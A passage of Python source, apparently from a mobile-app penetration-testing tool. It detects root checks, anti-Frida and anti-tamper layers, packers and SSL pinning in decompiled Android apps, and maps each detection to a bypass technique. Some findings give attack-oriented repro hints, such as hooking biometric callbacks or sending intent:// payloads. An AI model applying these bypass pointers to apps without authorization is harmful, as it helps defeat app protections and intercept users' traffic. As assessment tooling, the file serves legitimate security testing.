"""
Behavioral detection of root/jailbreak checks and SSL pinning — obfuscation
resilient.

The old engine matched vendor class-name substrings against raw dex bytes, so an
app whose classes were renamed by R8/DexGuard (a -> a.b.c) reported "nothing".
This module instead works over apktool's smali (and native .so strings), keying
on signals that SURVIVE renaming:

  * string constants  — su paths, root package ids, "test-keys", pin hashes,
    "onReceivedSslError" — are preserved verbatim in the dex string pool.
  * interface contracts — a class `.implements Ljavax/net/ssl/X509TrustManager;`
    stays detectable even if its name is `Lp3/a;`, and we can read its
    `checkServerTrusted` body to tell trust-all (disabled) from real pinning.
  * native libraries — filenames + strings inside .so for BoringSSL pinning /
    commercial RASP.

It also computes an obfuscation score and records the ACTUAL (possibly renamed)
class names of custom TrustManagers so the Frida generator can hook them by name.
"""

import os
import re

from . import deepscan  # reuse _op long-path helper + string extraction

# ---------------------------------------------------------------------------
#  smali signal tokens  (substring search; robust to renaming)
# ---------------------------------------------------------------------------
# id -> (category, layer, confidence, name, desc, guides, [substrings])
_SMALI_SIGNALS = [
    ("su-path-check", "root", "java", "high", "su binary path check",
     "Looks for the su binary in common on-disk locations.",
     ["frida-file-exists", "objection-root", "magisk-denylist", "smali-patch-root"],
     ["/system/xbin/su", "/system/bin/su", "/sbin/su", "/su/bin/su",
      "/system/bin/failsafe/su", "/data/local/xbin/su"]),
    ("root-packages", "root", "java", "high", "Root-management package check",
     "Enumerates installed packages looking for SuperSU / Magisk / Superuser.",
     ["objection-root", "magisk-denylist", "frida-rootbeer"],
     ["com.topjohnwu.magisk", "eu.chainfire.supersu", "com.noshufou.android.su",
      "com.koushikdutta.superuser", "com.thirdparty.superuser",
      "com.zachspong.temprootremovejb"]),
    ("rootbeer", "root", "java", "high", "RootBeer library",
     "The RootBeer library aggregates ~9 root checks.",
     ["frida-rootbeer", "objection-root", "magisk-denylist"],
     ["Lcom/scottyab/rootbeer", "com/scottyab/rootbeer"]),
    ("magisk-artifacts", "root", "java", "high", "Magisk artifact / path check",
     "Probes for Magisk files, mount namespace or its unix socket.",
     ["magisk-denylist", "magisk-shamiko", "frida-rootbeer"],
     ["/sbin/.magisk", "magisk.db", "MagiskManager", ".magisk/"]),
    ("test-keys", "root", "java", "medium", "Build tags 'test-keys' check",
     "Checks Build.TAGS for test-keys (custom/dev ROM).",
     ["frida-rootbeer", "objection-root", "magisk-props"],
     ["test-keys"]),
    ("safetynet", "root", "framework", "high", "SafetyNet Attestation",
     "Google SafetyNet attestation (server-verified device integrity).",
     ["safetynet-bypass", "magisk-denylist"],
     ["com/google/android/gms/safetynet", "SafetyNetApi"]),
    ("play-integrity", "root", "framework", "high", "Play Integrity API",
     "Play Integrity API — verdict signed by Google, checked server-side.",
     ["play-integrity-fix", "magisk-denylist"],
     ["com/google/android/play/core/integrity", "StandardIntegrityManager",
      "IntegrityManager"]),
    ("emulator-check", "root", "java", "medium", "Emulator detection",
     "Detects emulators (QEMU/Genymotion) via build props & device files.",
     ["frida-rootbeer", "objection-root"],
     ["goldfish", "ranchu", "/dev/qemu_pipe", "generic_x86", "vbox86", "genymotion"]),
    ("pairip", "root", "native", "high", "PairIP integrity protection (Google Play)",
     "Google Play's VM-based anti-tamper / integrity protection (PairIP). The app's "
     "bytecode is moved into an encrypted custom VM (libpairipcore.so, run via "
     "com.pairip.VMRunner.executeVM); it verifies the Play install source, the app "
     "signature, and watches for debuggers / Frida in native code. One of the "
     "hardest protections to bypass.",
     ["pairip-bypass"],
     ["Lcom/pairip/", "com/pairip/VMRunner", "com/pairip/licensecheck",
      "com/pairip/StartupLauncher", "com/pairip/SignatureCheck"]),

    ("anti-frida", "root", "java", "medium", "Anti-Frida / instrumentation check",
     "Looks for Frida / dynamic-instrumentation artefacts (frida-server, gum, an "
     "injected agent, or /data/local/tmp paths).",
     ["frida-antihook", "magisk-denylist"],
     ["re.frida.server", "frida-server", "gum-js-loop", "/data/local/tmp/frida",
      "frida_agent", "frida-gadget", "LIBFRIDA"]),
    ("anti-xposed", "root", "java", "medium", "Anti-Xposed / hook-framework check",
     "Detects the Xposed / EdXposed / LSPosed hooking frameworks.",
     ["frida-antihook", "magisk-denylist"],
     ["de.robv.android.xposed", "XposedBridge", "XposedHelpers", "edxposed",
      "io.github.lsposed", "lsposed"]),
    ("anti-debug", "root", "java", "medium", "Anti-debug check (TracerPid / ptrace)",
     "Checks for an attached debugger via TracerPid in /proc/self/status (or a "
     "ptrace self-attach).",
     ["frida-antidebug"],
     ["TracerPid", "/proc/self/status"]),
    ("app-shielding", "root", "framework", "high", "Commercial app-shielding / packer / RASP",
     "Commercial app-hardening / packer / RASP SDK (DexProtector, Appdome, Promon "
     "SHIELD, Guardsquare DexGuard RASP, Bangcle/SecNeo, Qihoo 360, Tencent Legu). "
     "Often encrypts the real DEX and runs native integrity/anti-hook checks.",
     ["app-shielding-bypass", "magisk-denylist"],
     ["Lcom/licel/dexprotector", "com/licel/dexprotector", "Lcom/appdome",
      "no/promon", "com/promon", "Lcom/secneo", "com/secneo/apkwrapper",
      "com/qihoo/util/StubApp", "com/tencent/StubShell", "com/stub/StubApp",
      "com/guardsquare"]),
    ("sig-verify", "root", "java", "high", "Signature verification / repackaging detection",
     "The app reads its own signing certificate at runtime (SigningInfo / "
     "getApkContentsSigners / PackageInfo.signatures) — typically to compare against a "
     "hardcoded value and refuse to run if it was re-signed (anti-repackaging / tamper check).",
     ["tamper-bypass", "magisk-denylist"],
     ["->getApkContentsSigners(", "Landroid/content/pm/SigningInfo;", "->getSigningInfo(",
      "Landroid/content/pm/PackageInfo;->signatures", "Landroid/content/pm/PackageInfo;->signingInfo",
      "GET_SIGNING_CERTIFICATES"]),
    ("installer-check", "root", "java", "medium", "Installer-source verification (anti-sideload)",
     "The app checks where it was installed from (getInstallerPackageName / "
     "getInstallSourceInfo), usually to require the Play Store and reject sideloaded/"
     "repackaged copies.",
     ["tamper-bypass"],
     ["->getInstallerPackageName(", "->getInstallSourceInfo("]),
    ("integrity-checksum", "root", "java", "medium", "Self-APK integrity / checksum check",
     "The app reads its own APK (getPackageCodePath / ApplicationInfo.sourceDir), typically "
     "to compute a CRC/hash of the installed package and detect tampering.",
     ["tamper-bypass"],
     ["->getPackageCodePath(", "Landroid/content/pm/ApplicationInfo;->sourceDir"]),
    ("js-tamper-protection", "root", "framework", "medium", "JavaScript tamper protection (Jscrambler / self-defending JS)",
     "Self-defending / anti-tamper JavaScript (Jscrambler or similar) is bundled — it adds "
     "runtime integrity, anti-debugging and domain/environment locks to the JS layer "
     "(React Native / Cordova / Capacitor / web content).",
     ["tamper-bypass", "frida-ssl-universal"],
     ["jscrambler", "Jscrambler", "_jscramblerPolyfill", "jscramblerTamper"]),
    ("codepush-signing", "root", "framework", "low", "CodePush bundle code-signing",
     "React Native CodePush with a configured public key — the over-the-air JS bundle is "
     "signature-verified, so a tampered or MITM'd update bundle is rejected.",
     ["tamper-bypass"],
     ["CodePushPublicKey", "codePushPublicKey", "Lcom/microsoft/codepush"]),

    ("okhttp-pinner", "ssl", "java", "high", "OkHttp CertificatePinner",
     "OkHttp CertificatePinner with sha256/ public-key pins.",
     ["objection-ssl-android", "frida-ssl-universal", "frida-okhttp"],
     ["Lokhttp3/CertificatePinner", "okhttp3/CertificatePinner",
      "Certificate pinning failure"]),
    ("trustkit-android", "ssl", "framework", "high", "TrustKit (Android)",
     "DataTheorem TrustKit pinning framework.",
     ["frida-ssl-universal", "objection-ssl-android", "nsc-repack"],
     ["com/datatheorem/android/trustkit"]),
    ("webview-sslerror", "ssl", "java", "medium", "WebView onReceivedSslError",
     "WebView SSL error callback — may enforce or dangerously ignore cert errors.",
     ["frida-webview-ssl"],
     ["onReceivedSslError"]),
    ("x509-tm-extensions", "ssl", "java", "high", "X509TrustManagerExtensions pinning",
     "Uses android.net.http.X509TrustManagerExtensions to manually verify / pin the "
     "server certificate chain.",
     ["frida-ssl-universal", "objection-ssl-android"],
     ["Landroid/net/http/X509TrustManagerExtensions", "X509TrustManagerExtensions"]),
    ("httpsconn-factory", "ssl", "java", "medium", "Custom SSLSocketFactory on HttpsURLConnection",
     "Installs an app-defined SSLSocketFactory / TrustManager on HttpsURLConnection "
     "(hand-rolled pinning — or a bypass if it trusts everything).",
     ["frida-ssl-universal", "objection-ssl-android"],
     ["setDefaultSSLSocketFactory", "HttpsURLConnection;->setSSLSocketFactory"]),
    ("volley-tls", "ssl", "java", "low", "Volley HurlStack custom TLS",
     "Volley networking via HurlStack with a custom SSLSocketFactory — possible pinning.",
     ["frida-ssl-universal", "objection-ssl-android"],
     ["Lcom/android/volley/toolbox/HurlStack", "com/android/volley/toolbox/HurlStack"]),
    ("cronet-pinning", "ssl", "framework", "high", "Cronet public-key pinning",
     "Chromium Cronet with addPublicKeyPins() certificate pinning.",
     ["frida-native-ssl", "frida-ssl-universal"],
     ["addPublicKeyPins", "Lorg/chromium/net/CronetEngine;->addPublicKeyPins"]),
    ("rn-ssl-pinning", "ssl", "framework", "high", "React Native SSL pinning bridge",
     "A React Native pinning module (react-native-ssl-pinning / react-native-pinch).",
     ["frida-ssl-universal", "objection-ssl-android"],
     ["Lcom/toyberman", "RNSslPinning", "Lcom/localz/PinchModule"]),
]

# native .so string signals
_NATIVE_SIGNALS = [
    ("conscrypt-native-ssl", "ssl", "native", "medium", "Native / BoringSSL pinning",
     "Cert-chain verification / pinning in a native .so (needs a native hook).",
     ["frida-native-ssl", "objection-ssl-android"],
     [b"ssl_verify_cert_chain", b"X509_verify_cert", b"ssl_crypto_x509"]),
    ("freerasp", "root", "native", "medium", "freeRASP / commercial RASP",
     "RASP SDK (Talsec freeRASP or similar) doing native root/hook/tamper checks.",
     ["frida-native-rasp", "magisk-denylist"],
     [b"talsec", b"freerasp", b"AppSecureRoom"]),
    ("flutter-pinning", "ssl", "native", "medium", "Flutter TLS customisation / pinning",
     "Dart TLS customisation / certificate pinning in Flutter native code "
     "(badCertificateCallback / setTrustedCertificatesBytes, or a pinning plugin such as "
     "http_certificate_pinning / ssl_pinning_plugin). Flutter ships its own BoringSSL trust "
     "store, so bypass needs reFlutter or a libflutter.so hook — Java/objection hooks will NOT work.",
     ["flutter-ssl"],
     [b"badCertificateCallback", b"setTrustedCertificatesBytes", b"http_certificate_pinning",
      b"ssl_pinning_plugin", b"HttpCertificatePinning", b"CertificatePinning"]),
    ("anti-frida-native", "root", "native", "medium", "Native anti-Frida / anti-debug",
     "Native code probes for Frida or a debugger (frida strings, gum, TracerPid) — "
     "needs a native hook / patch to defeat.",
     ["frida-antihook", "frida-antidebug"],
     [b"gum-js-loop", b"re.frida.server", b"frida-agent", b"LIBFRIDA", b"TracerPid"]),
    ("native-emulator", "root", "native", "medium", "Native emulator / sandbox detection",
     "Native code probes for an emulator or sandbox (QEMU goldfish/ranchu, Genymotion, "
     "BlueStacks, VirtualBox) — common in RASP and anti-analysis layers. Needs a native "
     "hook/patch to defeat (Java emulator-check bypasses will not reach it).",
     ["frida-rootbeer", "objection-root"],
     [b"ro.kernel.qemu", b"qemu_pipe", b"init.goldfish", b"goldfish", b"ranchu",
      b"genymotion", b"bluestacks", b"vbox86", b"nox-prop"]),
]

_LIB_PREFIXES = (
    "Lokhttp3", "Lokio", "Landroid", "Ljava", "Ljavax", "Lkotlin", "Lcom/android",
    "Lorg/bouncycastle", "Lorg/spongycastle", "Lcom/google", "Lorg/apache",
    "Lretrofit2", "Lcom/squareup", "Lio/grpc", "Lorg/conscrypt", "Lorg/chromium",
    "Lcom/datatheorem", "Ltrustkit", "Lcz/msebera", "Landroidx",
    "Lcom/facebook", "Lcom/huawei", "Lio/ktor", "Lio/netty", "Lokhttp",
    "Lcom/microsoft", "Lcom/amazonaws", "Lcom/adobe", "Lcom/newrelic",
    "Lcom/appsflyer", "Lcom/braze", "Lcom/segment", "Lcom/mparticle",
    "Lretrofit", "Lorg/eclipse", "Lorg/jetbrains", "Lcom/rnfs",
    "Lcom/ReactNativeBlobUtil", "Lcom/reactnativecommunity", "Lorg/cocos2dx",
    "Lcom/cloudinary", "Lcom/stripe", "Lcom/paypal", "Lcom/braintree",
    # telemetry / observability / JOSE libraries ship their own TLS & token
    # plumbing (TrustManagers, PEM/JWT helpers) — that is the library's code,
    # not the app's own pinning/validation logic.
    "Lio/opentelemetry", "Lio/opencensus", "Lio/opentracing", "Lcom/datadog",
    "Lio/sentry", "Lcom/nimbusds", "Lorg/jose4j",
)

_FRAMEWORK_LIBS = [
    ("flutter", "Flutter", "libflutter.so",
     "Flutter has its OWN BoringSSL trust store and IGNORES the system/user CA "
     "store and network security config. Use reFlutter or a libflutter.so native "
     "hook — objection/Java SSL hooks will NOT work.", ["flutter-ssl"]),
    ("react-native", "React Native", "libreactnativejni.so",
     "Network goes through OkHttp under the hood, so standard OkHttp/Java hooks "
     "usually work; pinning may also be declared in JS.",
     ["frida-ssl-universal", "objection-ssl-android"]),
    ("xamarin", "Xamarin / .NET MAUI", "libmonodroid.so",
     "HTTP stack is Mono/.NET, not Java — standard Java SSL hooks miss it.",
     ["frida-ssl-universal"]),
    ("unity", "Unity", "libunity.so",
     "Networking via il2cpp/Mono in native code — needs a native/il2cpp hook.",
     ["frida-native-ssl"]),
]


# ---------------------------------------------------------------------------
#  smali scan (parallel)
# ---------------------------------------------------------------------------
# commercial packers/RASP detected by their native lib filename (strong signal,
# survives all Java/smali obfuscation). substring match against each .so name.
_PACKER_SO = [
    ("libdexprotector", "DexProtector"),
    ("libjiagu", "Qihoo 360 Jiagu packer"),
    ("libsecexe", "Bangcle / SecNeo packer"),
    ("libsecmain", "Bangcle / SecNeo packer"),
    ("libDexHelper", "SecShell / DexHelper packer"),
    ("libmobisec", "Alibaba Mobisec packer"),
    ("libtup", "Tencent Legu packer"),
    ("libshella", "Tencent Legu packer"),
    ("libpromon", "Promon SHIELD"),
    ("libappdome", "Appdome"),
    ("libddog", "Nagain packer"),
    ("libnesec", "NetEase packer"),
]

# Native anti-tamper / anti-hook / RASP / integrity libraries, detected by their
# .so filename (substring, case-insensitive). Distinct from _PACKER_SO (which
# encrypt the whole DEX): these run runtime tamper / hook / root checks in native
# code, so they survive every Java/smali hook and need a native Frida hook on the
# .so to defeat. Kept high-signal to avoid flagging ordinary libraries.
_RASP_SO = [
    ("libtoolchecker", "anti-tooling / integrity checker"),
    ("libantitamper", "native anti-tamper"),
    ("libtampercheck", "native anti-tamper"),
    ("libantifrida", "native anti-Frida"),
    ("libantihook", "native anti-hooking"),
    ("libantidebug", "native anti-debug"),
    ("librootbeer", "RootBeer native root detection"),
    ("libjailmonkey", "JailMonkey root/JB detection (RN)"),
    ("libdetectfrida", "native Frida detection"),
    ("libappsealing", "AppSealing RASP"),
    ("libdexguard", "Guardsquare DexGuard native RASP"),
    ("libguardsquare", "Guardsquare native RASP"),
    ("libappdome", "Appdome RASP"),
    ("libvkey", "V-Key V-OS RASP"),
    ("libvosw", "V-Key V-OS RASP"),
    ("libwhitebox", "white-box crypto / RASP"),
    ("libinsidesecure", "Rambus / Inside Secure RASP"),
    ("libbuildchecker", "build / environment integrity checker"),
    ("libintegrity", "native integrity checker"),
]


_TM_IFACE = "Ljavax/net/ssl/X509TrustManager;"
_HV_IFACE = "Ljavax/net/ssl/HostnameVerifier;"
_CLASS_RE = re.compile(r"^\.class[^\n]*\s(L[^\s;]+;)", re.M)
_CHECK_SRV = re.compile(r"\.method[^\n]*checkServerTrusted.*?\.end method", re.S)

# ---------------------------------------------------------------------------
#  auth-surface signals (broken-access-control / auth-bypass surface)
#  matched as lowercase substrings against smali text — distinctive enough to
#  avoid noise. Keyed group -> distinctive tokens.
# ---------------------------------------------------------------------------
_AUTH_CODE = {
    "guest-access": ["continueasguest", "loginasguest", "guestlogin", "guest_login",
                     "skiplogin", "skip_login", "isguest", "guestmode", "guestsession",
                     "guestuser", "guesttoken", "as_guest", "browseasguest"],
    "anon-access": ["signinanonymously", "anonymouslogin", "anonymous_login",
                    "anonymousauth", "loginanonymous", "authanonymous"],
    "clientside-auth": ["ispremium", "isadmin", "isvip", "ispro(", "isloggedin",
                        "ispaiduser", "isentitled", "hasactivesubscription",
                        "isunlocked", "issubscribed", "isauthorized", "isauthenticated"],
}
_AUTH_ALL = [(g, t) for g, toks in _AUTH_CODE.items() for t in toks]

# dotted library-package prefixes — auth signals inside these are framework noise,
# not the app's own authorization logic
_LIB_DOTTED = (
    "android.", "androidx.", "kotlin.", "kotlinx.", "java.", "javax.", "org.",
    "com.google.", "com.facebook.", "com.huawei.", "io.ktor.", "io.netty.",
    "okhttp3.", "okio.", "retrofit2.", "com.squareup.", "com.microsoft.",
    "com.amazonaws.", "com.adobe.", "com.appsflyer.", "com.braze.", "com.stripe.",
    "com.google.firebase.", "kotlin.jvm.", "dagger.", "j$.",
    # common third-party SDKs (analytics / marketing / WebView wrappers) whose
    # own code legitimately uses these APIs — not the app's own logic.
    "com.moengage.", "com.moe.", "com.pichillilorenzo.", "io.flutter.", "com.clevertap.",
    "com.webengage.", "com.onesignal.", "io.sentry.", "com.flurry.", "com.mixpanel.",
    "com.segment.", "com.newrelic.", "com.mparticle.", "com.airbnb.", "com.bumptech.",
    "com.rudderstack.", "com.datadog.", "zendesk.", "com.zendesk.", "com.intercom.",
    "com.cloudinary.", "com.paypal.", "com.braintreepayments.", "com.checkout.",
    "io.reactivex.", "rx.", "com.android.", "androidx.webkit.", "org.chromium.",
    "io.opentelemetry.", "io.opencensus.", "io.opentracing.", "com.nimbusds.",
    "org.jose4j.",
)


# ---------------------------------------------------------------------------
#  SSL evidence gate
#  Several SSL signals only prove that a pinning LIBRARY CLASS is on the
#  classpath (e.g. OkHttp bundles okhttp3/CertificatePinner whether or not the
#  app configures a single pin). Real pinning needs a configured pin — a sha256/
#  pin literal or a CertificatePinner builder. Without that evidence these are
#  reported UNVERIFIED (presence-only) and excluded from the layer count and
#  protection score, so an app that merely links a TLS library isn't scored as
#  "strongly protected". Confirm flags are gathered app-wide by the smali worker.
# ---------------------------------------------------------------------------
_SSL_PRESENCE_ONLY = {
    "okhttp-pinner": {"_cfm_pin"},
    "x509-tm-extensions": {"_cfm_pin"},
    "httpsconn-factory": {"_cfm_pin"},
    "volley-tls": {"_cfm_pin"},
}
# onReceivedSslError alone is ambiguous — it as often IGNORES cert errors
# (handler.proceed(), a MITM hole) as enforces them — so it never counts as
# confirmed pinning on presence alone.
_SSL_ALWAYS_UNVERIFIED = {"webview-sslerror"}
# token (in any smali) -> the confirm flag it raises
_SSL_CONFIRM_TOKENS = (
    ("_cfm_pin", "CertificatePinner$Builder"),
    ("_cfm_pin", "sha256/"),
    ("_cfm_pin", "sha1/"),
)


def _gate_ssl_evidence(ssl, cfm):
    """Mark SSL mechanisms that only prove a library class is present (no
    configured pin/validation found anywhere) as unverified/presence-only, so
    they do not inflate the layer count or protection score. `cfm` is the set of
    confirm flags found app-wide. A mechanism already behaviourally verified
    (verified is True, e.g. an app-owned custom TrustManager) is left intact."""
    for m in ssl:
        if m.get("verified") is True:
            continue
        sid = m.get("id")
        need = _SSL_PRESENCE_ONLY.get(sid)
        if sid in _SSL_ALWAYS_UNVERIFIED or (need is not None and not (need & cfm)):
            m["confidence"] = "low"
            m["verified"] = False
            m["unverified"] = True
            m["presence_only"] = True
            if "unused library class?" not in m.get("desc", ""):
                m["desc"] = m.get("desc", "").rstrip() + (
                    "  NOTE (unused library class?): only the class reference was found — "
                    "no configured pin (a sha256/ literal or CertificatePinner builder) or "
                    "validation code was detected. This may be library code the app never "
                    "activates, not active pinning. Confirm dynamically (proxy + system CA).")
    return ssl


def _eff(mechs):
    """Mechanisms that count as real protection layers: presence-only / debunked
    (unverified, or verified explicitly False) ones are excluded."""
    return [m for m in mechs
            if not (m.get("unverified") or m.get("verified") is False)]


# ---------------------------------------------------------------------------
#  behavioural code signals (HackTricks-aligned): a method/API reference in an
#  APP-OWNED class. Each yields a located finding. Tokens are smali method refs
#  (present verbatim in apktool smali), so these survive renaming of the class.
# ---------------------------------------------------------------------------
_BEHAVIOR_SIGNALS = [
    # ---- dangerous APIs / behaviours ----
    {"id": "cmd-exec", "tokens": ["Ljava/lang/Runtime;->exec(", "Ljava/lang/ProcessBuilder;-><init>"],
     "severity": "medium", "category": "code", "masvs": "MASVS-CODE-1",
     "title": "OS command execution (Runtime.exec / ProcessBuilder)",
     "desc": "The app executes OS commands via Runtime.exec()/ProcessBuilder.",
     "risk": "If any part of the command is attacker-influenced (intent extra, deep link, file content), this is "
             "command injection. Even fixed commands (e.g. probing for su) leak behaviour.",
     "repro": ["Locate the exec/ProcessBuilder call and trace its arguments to any external input."],
     "mit": "Avoid shelling out; if unavoidable, use a fixed argv array with no user input."},
    {"id": "dynamic-code-load", "tokens": ["Ldalvik/system/DexClassLoader;", "Ldalvik/system/InMemoryDexClassLoader;"],
     "severity": "medium", "category": "code", "masvs": "MASVS-CODE-2",
     "title": "Dynamic code loading (DexClassLoader)",
     "desc": "The app loads DEX/JAR code at runtime via DexClassLoader / InMemoryDexClassLoader.",
     "risk": "If the loaded code comes from external storage, the network, or any writable/unverified location, an "
             "attacker who controls that source achieves code execution in the app.",
     "repro": ["Find the loader and the path/stream it loads; check whether the source is writable or unsigned."],
     "mit": "Load only from the app's own signed APK; verify a signature before loading any external code."},
    {"id": "sms-send", "tokens": ["->sendTextMessage(", "->sendMultipartTextMessage("],
     "severity": "info", "category": "code", "masvs": "MASVS-CODE-1",
     "title": "Sends SMS programmatically",
     "desc": "The app sends SMS via SmsManager.",
     "risk": "SMS-sending capability is abused by toll-fraud/malware; confirm it's user-initiated and not reachable "
             "from an exported component or attacker input.",
     "repro": ["Trace what triggers the send and whether the number/body are attacker-influenced."],
     "mit": "Gate SMS sending behind explicit user action; never derive recipient/body from untrusted input."},
    {"id": "intent-redirect", "tokens": ["Landroid/content/Intent;->parseUri("],
     "severity": "high", "category": "platform", "masvs": "MASVS-PLATFORM-1",
     "title": "Intent redirection (Intent.parseUri)",
     "desc": "The app builds an Intent from a string via Intent.parseUri (often from a URL/deep link) and may launch it.",
     "risk": "An attacker can craft an intent:// URI that targets a non-exported component, grants itself access to "
             "providers, or redirects the app's identity (intent redirection / 'Intent injection').",
     "repro": ["Reach the parseUri path with an intent:// payload (e.g. via a deep link) targeting an internal component."],
     "mit": "Sanitize parsed Intents: strip component/package/flags, allowlist the action/data, never forward to startActivity with app permissions."},
    {"id": "sql-raw-query", "tokens": ["->rawQuery(", "->execSQL("],
     "severity": "info", "category": "code", "masvs": "MASVS-CODE-1",
     "title": "Raw SQL queries (SQL-injection surface)",
     "desc": "The app runs raw SQL via rawQuery/execSQL.",
     "risk": "If any query is built by string concatenation with external input (intent/provider/file), it is SQL-injectable.",
     "repro": ["Inspect the query strings for concatenation of user-controlled values."],
     "mit": "Use parameterised queries (selectionArgs / bound parameters) exclusively."},
    {"id": "biometric-auth", "tokens": ["Landroidx/biometric/BiometricPrompt", "Landroid/hardware/biometrics/BiometricPrompt",
                                        "Landroid/hardware/fingerprint/FingerprintManager", "Landroid/app/KeyguardManager;->"],
     "severity": "info", "category": "auth", "masvs": "MASVS-AUTH-2",
     "title": "Local / biometric authentication present",
     "desc": "The app uses BiometricPrompt / FingerprintManager / KeyguardManager for local authentication.",
     "risk": "Local auth that only gates the UI (an onAuthenticationSucceeded callback) is Frida-bypassable; the "
             "protected action must be re-authorised server-side or bound to a KeyStore key requiring auth.",
     "repro": ["Frida-hook the success callback to always fire; confirm whether the sensitive action still requires the backend."],
     "mit": "Bind sensitive operations to a biometric-gated KeyStore key (setUserAuthenticationRequired) and re-verify server-side."},
    # ---- storage / data exposure ----
    {"id": "world-readable-storage",
     "tokens": ["MODE_WORLD_READABLE", "MODE_WORLD_WRITEABLE", "MODE_WORLD_WRITABLE"],
     "severity": "medium", "category": "storage", "masvs": "MASVS-STORAGE-1", "cwe": "CWE-276",
     "title": "World-readable/writable file or prefs (MODE_WORLD_*)",
     "desc": "The app opens a file or SharedPreferences with MODE_WORLD_READABLE/WRITEABLE.",
     "risk": "Any other app on the device can read (or modify) that file — tokens, prefs or PII stored there leak "
             "across the app sandbox. These modes are deprecated and throw on modern Android but still ship in code.",
     "repro": ["Find the openFileOutput/getSharedPreferences call using this mode and inspect what it stores."],
     "mit": "Use MODE_PRIVATE; share data via a permission-guarded ContentProvider or FileProvider, never world modes."},
    {"id": "insecure-deserialization",
     "tokens": ["Ljava/io/ObjectInputStream;->readObject", "Ljava/io/ObjectInputStream;->readUnshared"],
     "severity": "medium", "category": "code", "masvs": "MASVS-CODE-1", "cwe": "CWE-502",
     "title": "Java deserialization (ObjectInputStream.readObject)",
     "desc": "The app deserializes Java objects with ObjectInputStream.",
     "risk": "If the serialized bytes come from an Intent extra, file, IPC or the network, a crafted payload can "
             "corrupt state or (with the right gadgets on the classpath) execute code.",
     "repro": ["Trace the stream passed to readObject() back to any external/untrusted source."],
     "mit": "Avoid Java serialization for untrusted data; use a safe format (JSON/protobuf) with strict schema validation."},
    # ---- privacy / device fingerprinting ----
    {"id": "device-id-collection",
     "tokens": ["->getDeviceId(", "->getImei(", "->getSubscriberId(", "->getSimSerialNumber(", "->getLine1Number("],
     "severity": "low", "category": "pii", "masvs": "MASVS-PRIVACY-1", "cwe": "CWE-359",
     "title": "Reads persistent device identifiers (IMEI / IMSI / phone number)",
     "desc": "The app reads hardware/SIM identifiers (IMEI, IMSI, SIM serial, phone number).",
     "risk": "These are non-resettable identifiers that track the user across installs and are restricted by Play "
             "policy and privacy law. Logging or sending them to third parties is a privacy and compliance issue.",
     "repro": ["Find the TelephonyManager call and check whether the value is logged or sent off-device."],
     "mit": "Use a resettable ID (e.g. a random UUID in app storage, or the Advertising ID with consent); never IMEI/IMSI."},
    {"id": "installed-apps-enumeration",
     "tokens": ["->getInstalledPackages(", "->getInstalledApplications(", "->queryIntentActivities("],
     "severity": "info", "category": "pii", "masvs": "MASVS-PRIVACY-1", "cwe": "CWE-359",
     "title": "Enumerates installed apps",
     "desc": "The app queries the full list of installed packages/applications.",
     "risk": "The installed-app list is a strong fingerprinting and profiling signal (and a sensitive Play "
             "permission, QUERY_ALL_PACKAGES). Often used by analytics/ad SDKs rather than core functionality.",
     "repro": ["Check which component calls it and whether the list is sent to a backend or SDK."],
     "mit": "Query only the specific packages you need (<queries> element); avoid QUERY_ALL_PACKAGES."},
    # ---- IPC ----
    {"id": "sticky-broadcast", "tokens": ["->sendStickyBroadcast(", "->sendStickyOrderedBroadcast("],
     "severity": "low", "category": "platform", "masvs": "MASVS-PLATFORM-1", "cwe": "CWE-927",
     "title": "Sticky broadcast (sendStickyBroadcast)",
     "desc": "The app sends a sticky broadcast.",
     "risk": "Sticky broadcasts have no delivery permission and linger on the system — any app can read their data, "
             "and the API is deprecated for exactly this reason. Sensitive payloads leak to other apps.",
     "repro": ["Inspect the broadcast's Intent extras for sensitive data readable by any receiver."],
     "mit": "Use a non-sticky, permission-protected broadcast or LocalBroadcastManager / explicit delivery."},
]
_BEH_BY_ID = {s["id"]: s for s in _BEHAVIOR_SIGNALS}


def _smali_worker(files):
    """Scan a batch of smali files; return partial signals."""
    found = {}                 # signal_id -> example evidence string
    custom_tms = []            # (class, trust_all_bool)
    auth = {}                  # auth signal group -> (token, class)
    for ap, rel in files:
        try:
            with open(deepscan._op(ap), "rb") as f:
                b = f.read(4 * 1024 * 1024)
        except OSError:
            continue
        text = b.decode("utf-8", "replace")
        for sig in _SMALI_SIGNALS:
            sid, subs = sig[0], sig[7]
            if sid in found:
                continue
            for s in subs:
                if s in text:
                    found[sid] = s
                    break
        # SSL confirm tokens: evidence a pin is actually CONFIGURED by the APP
        # (not just that a pinning library class is on the classpath — OkHttp's
        # own CertificatePinner class contains the literal "sha256/", so the
        # token must come from an APP-OWNED class, not a library). Gathered
        # app-wide; consumed by _gate_ssl_evidence after the per-file merge.
        if any(_ck not in found and _ctok in text for _ck, _ctok in _SSL_CONFIRM_TOKENS):
            _cm = _CLASS_RE.search(text)
            _ccls = _cm.group(1) if _cm else ""
            if not _ccls.startswith(_LIB_PREFIXES):
                for _ck, _ctok in _SSL_CONFIRM_TOKENS:
                    if _ck not in found and _ctok in text:
                        found[_ck] = "1"
        # auth-surface tokens (only need one app-owned example per group; skip
        # signals inside library packages — framework noise, not app auth logic)
        low = text.lower()
        for grp, tok in _AUTH_ALL:
            if grp in auth:
                continue
            if tok in low:
                cm = _CLASS_RE.search(text)
                cls = cm.group(1)[1:-1].replace("/", ".") if cm else rel
                if cls.startswith(_LIB_DOTTED):
                    continue
                auth[grp] = (tok.rstrip("("), cls)
        # deep-link -> WebView taint: a class that reads intent input AND drives a
        # WebView with it (loadUrl/loadData) — classic XSS/RCE-via-deeplink chain
        if "webview-taint" not in found and ("loadUrl" in text or "loadData" in text):
            if any(t in text for t in ("getStringExtra", "getData(", "getIntent(",
                                       "getExtras(", "getQueryParameter")):
                cm = _CLASS_RE.search(text)
                cls = cm.group(1)[1:-1].replace("/", ".") if cm else rel
                if not cls.startswith(_LIB_DOTTED):
                    found["webview-taint"] = cls
        # mutable PendingIntent (hijackable on Android 12+)
        if "pendingintent-mutable" not in found and "Landroid/app/PendingIntent;->get" in text:
            if "FLAG_IMMUTABLE" not in text and "0x4000000" not in text:
                cm = _CLASS_RE.search(text)
                cls = cm.group(1)[1:-1].replace("/", ".") if cm else rel
                if not cls.startswith(_LIB_DOTTED):
                    found["pendingintent-mutable"] = cls
        # behavioural code signals (webview config, dangerous APIs, intent redirect,
        # biometric, clipboard, external storage) — first app-owned class wins.
        for _bsig in _BEHAVIOR_SIGNALS:
            _bk = "_beh_" + _bsig["id"]
            if _bk in found:
                continue
            if any(t in text for t in _bsig["tokens"]):
                cm = _CLASS_RE.search(text)
                cls = cm.group(1)[1:-1].replace("/", ".") if cm else rel
